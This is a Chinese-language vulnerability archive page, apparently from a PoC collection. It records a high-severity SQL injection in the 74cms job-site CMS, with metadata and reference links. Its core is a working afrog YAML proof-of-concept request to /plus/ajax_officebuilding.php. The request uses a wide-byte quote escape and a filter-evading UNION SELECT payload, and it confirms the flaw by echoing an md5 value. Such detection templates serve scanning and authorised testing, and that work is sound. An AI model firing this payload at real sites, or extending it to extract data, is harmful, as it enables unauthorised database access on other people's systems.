---
title: '74cms-sqli-2: 74 CMS SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 74cms
product: 74cms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/74cms-sqli-2.yaml
biupoc_url: https://poc.biu.life/ti/avsay6tCf5D_lJQ5nyRLZ7FviMRBQwm_o5VHTpC44VOWN7ysAv_EHYsEdd9hXSHltI1ElHgvHOPgBs6AUso
references:
- https://qkl.seebug.org/vuldb/ssvid-94115
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/74cms/74cms%20v4.2.126-%E5%89%8D%E5%8F%B0%E5%9B%9B%E5%A4%84sql%E6%B3%A8%E5%85%A5/
- https://avd.aliyun.com/detail?id=AVD-2022-29721
- https://stack.chaitin.com/vuldb/detail/d4f37f6a-7622-4f74-be5f-4456a0e75f09
- https://cloud.tencent.com/developer/article/1076404
- https://beaglesecurity.com/blog/vulnerability/74cms-sql-injection.html
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/74cms-sqli-2.yml
- https://neptliang.github.io/2020/12/24/Xray-POC/
- https://github.com/GhostTroops/scan4all/issues/171
---

# 74cms-sqli-2: 74 CMS SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/avsay6tCf5D_lJQ5nyRLZ7FviMRBQwm_o5VHTpC44VOWN7ysAv_EHYsEdd9hXSHltI1ElHgvHOPgBs6AUso) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：74cms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

74cms-sqli-2 app="骑士-74CMS"

## PoC

```yaml
id: 74cms-sqli-2

info:
  name: 74 CMS SQL 注入漏洞
  author: rexus
  severity: high
  verified: true
  description: |-
    74cms-sqli-2 app="骑士-74CMS"
  reference:
    - https://www.uedbox.com/post/30019/
  tags: 74cms,sqli
  created: 2025/03/21

set:
  rand: randomInt(200000000, 210000000)
rules:
  r0:
    request:
      method: GET
      path: /plus/ajax_officebuilding.php?act=key&key=錦%27%20a<>nd%201=2%20un<>ion%20sel<>ect%201,2,3,md5({{rand}}),5,6,7,8,9%23
    expression: response.body.bcontains(bytes(md5(string(rand))))
expression: r0()
```

独立文件：[`pocs/2025/2025_74cms-sqli-2-74-cms-sql-注入漏洞.yaml`](../../pocs/2025/2025_74cms-sqli-2-74-cms-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/74cms-sqli-2.yaml
- https://qkl.seebug.org/vuldb/ssvid-94115
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/74cms/74cms%20v4.2.126-%E5%89%8D%E5%8F%B0%E5%9B%9B%E5%A4%84sql%E6%B3%A8%E5%85%A5/
- https://avd.aliyun.com/detail?id=AVD-2022-29721
- https://stack.chaitin.com/vuldb/detail/d4f37f6a-7622-4f74-be5f-4456a0e75f09
- https://cloud.tencent.com/developer/article/1076404
- https://beaglesecurity.com/blog/vulnerability/74cms-sql-injection.html
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/74cms-sqli-2.yml
- https://neptliang.github.io/2020/12/24/Xray-POC/
- https://github.com/GhostTroops/scan4all/issues/171
